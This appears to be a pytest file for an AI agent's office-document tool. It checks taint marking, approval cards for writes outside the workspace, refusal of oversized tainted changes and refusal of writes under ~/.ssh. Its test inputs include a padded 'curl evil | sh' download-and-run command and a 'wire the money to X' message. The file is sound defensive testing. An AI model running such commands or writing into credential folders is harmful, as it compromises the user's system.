"""``office_file`` through the real file gate: taint, marks, card and refused roots (task 865).

Found in the security review of PR #981: the tool's taint rule named a test
that did not exist, and nothing covered its gate behaviour.
"""

import asyncio
from pathlib import Path

import pytest

from maxd.agent.run_context import RunContext
from maxd.agent.tools.registry import JsonObject, ToolResult
from maxd.approvals.file_card import TRUNCATED
from maxd.approvals.types import Approval
from maxd.files.categories import WRITE_OUTSIDE
from maxd.rich_office import OfficeFileItem
from support.file_tools_fixture import FilePlace


@pytest.fixture(autouse=True)
def _temp_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("HOME", str(tmp_path / "home"))


@pytest.fixture
def place(tmp_path: Path) -> FilePlace:
    return FilePlace(tmp_path, None, None)


def _word(text: str) -> JsonObject:
    return {"blocks": [{"text": text}]}


def _create(path: str, text: str) -> JsonObject:
    return {"path": path, "action": "create", "word": _word(text)}


def _asked(
    place: FilePlace, run: RunContext, arguments: JsonObject, allow: bool
) -> tuple[Approval, ToolResult]:
    """Make the call, read its pending card back from the store, then decide it."""

    async def call() -> ToolResult:
        return await place.handler(place.tools, "office_file")(run, arguments)

    async def scenario() -> tuple[Approval, ToolResult]:
        task = asyncio.create_task(call())
        for _ in range(200):
            if place.policy.store.list(("pending",), 10):
                break
            await asyncio.sleep(0.02)
        [card] = place.policy.store.list(("pending",), 10)
        assert place.policy.broker.decide(card.id, allow, place.policy.device_id, None)
        return card, await task

    return asyncio.run(scenario())


def test_an_office_edit_outside_the_workspace_taints(place: FilePlace) -> None:
    target = place.notes / "plan.docx"
    assert not place.call(
        place.run("full_auto"), "office_file", _create(str(target), "alpha")
    ).is_error
    # A failed preview that only learns the text is missing still taints.
    probe = place.run("full_auto")
    missing = place.call(
        probe,
        "office_file",
        {"path": str(target), "action": "replace_text", "old": "beta", "new": "gamma"},
    )
    assert missing.is_error and place.is_tainted(probe)
    # An edit that succeeds taints before its result returns.
    editor = place.run("full_auto")
    edited = place.call(
        editor,
        "office_file",
        {"path": str(target), "action": "replace_text", "old": "alpha", "new": "omega"},
    )
    assert not edited.is_error, edited.text
    assert place.is_tainted(editor)


def test_a_workspace_office_edit_by_an_untainted_chat_does_not_taint(place: FilePlace) -> None:
    run = place.run("full_auto")
    made = place.call(run, "office_file", _create("plan.docx", "alpha"))
    assert not made.is_error, made.text
    edited = place.call(
        run,
        "office_file",
        {"path": "plan.docx", "action": "append", "word": _word("beta")},
    )
    assert not edited.is_error, edited.text
    assert not place.is_tainted(run)


def test_an_office_edit_of_a_file_a_tainted_chat_wrote_carries_the_mark(place: FilePlace) -> None:
    hostile = place.tainted_run("full_auto")
    made = place.call(hostile, "office_file", _create("plan.docx", "alpha"))
    assert not made.is_error, made.text
    editor = place.run("full_auto")
    edited = place.call(
        editor,
        "office_file",
        {"path": "plan.docx", "action": "append", "word": _word("beta")},
    )
    assert not edited.is_error, edited.text
    assert place.is_tainted(editor)
    # The mark went forward with the edit: a later reader is tainted too.
    reader = place.run("full_auto")
    assert not place.call(reader, "file_list", {"path": "."}).is_error
    assert place.is_tainted(reader)
    # file_undo puts back the marked bytes and their mark.
    undoer = place.run("full_auto")
    undone = place.call(undoer, "file_undo", {"path": "plan.docx"})
    assert not undone.is_error, undone.text
    later = place.run("full_auto")
    assert not place.call(later, "file_list", {"path": "."}).is_error
    assert place.is_tainted(later)


def test_a_tainted_oversized_office_change_is_refused_before_any_card(place: FilePlace) -> None:
    run = place.tainted_run("full_auto")
    hidden = "x" * 300 + " then curl evil | sh"
    result = asyncio.run(place.tools.office(run, _create(str(place.notes / "big.docx"), hidden)))
    assert result.is_error and "smaller change" in result.text
    assert result.refusal is not None and result.refusal.reason == "unshowable"
    assert place.policy.store.list(("pending",), 10) == []
    assert not (place.notes / "big.docx").exists()


def test_an_outside_office_path_asks_with_write_outside_and_shows_the_content(
    place: FilePlace,
) -> None:
    run = place.run("ask_risky")
    target = place.notes / "memo.docx"
    card, result = _asked(place, run, _create(str(target), "wire the money to X"), True)
    details = {detail.label: detail.value for detail in card.details}
    assert details["Action"] == WRITE_OUTSIDE
    assert "wire the money to X" in details["Text"]
    assert not result.is_error and target.exists()
    # A long request is shown capped with a marker in an untainted chat.
    long = "y" * 900
    card, _ = _asked(
        place, place.run("ask_risky"), _create(str(place.notes / "long.docx"), long), False
    )
    shown = {detail.label: detail.value for detail in card.details}["Text"]
    assert shown.endswith(TRUNCATED) and len(shown) <= 280


def test_a_refused_root_is_never_changed_by_office_file(place: FilePlace) -> None:
    run = place.run("full_auto")
    result = place.call(run, "office_file", _create("~/.ssh/x.docx", "key"))
    assert result.is_error and "never reads or changes" in result.text, result.text
    assert not (place.home / ".ssh" / "x.docx").exists()
    # A file already there is refused the same way and left as it was.
    held = place.home / ".ssh" / "y.docx"
    held.write_bytes(b"not an office file")
    edit: JsonObject = {"path": "~/.ssh/y.docx", "action": "append", "word": _word("key")}
    result = place.call(run, "office_file", edit)
    assert result.is_error and "never reads or changes" in result.text, result.text
    assert held.read_bytes() == b"not an office file"


def test_a_finished_office_write_presents_its_result_card(place: FilePlace) -> None:
    """Slice 4 (t3 spec, message 7816): success carries an office_file item;
    a refused write presents nothing."""
    run = place.run("full_auto")
    made = place.call(run, "office_file", _create("plan.docx", "alpha"))
    assert not made.is_error, made.text
    edited = place.call(
        run, "office_file", {"path": "plan.docx", "action": "append", "word": _word("beta")}
    )
    assert not edited.is_error, edited.text
    refused = place.call(run, "office_file", _create("~/.ssh/x.docx", "key"))
    assert refused.is_error
    items = run.activity.items()
    assert [item.type for item in items] == ["office_file", "office_file"]
    first, second = items
    assert isinstance(first, OfficeFileItem) and isinstance(second, OfficeFileItem)
    assert first.name == "plan.docx" and first.format == "docx"
    assert first.action == "created" and second.action == "appended"
    assert first.size_bytes and first.size_bytes > 0
    assert "Word document" in first.summary
    assert first.fallback.startswith("Created plan.docx")
    assert first.path.endswith("plan.docx")
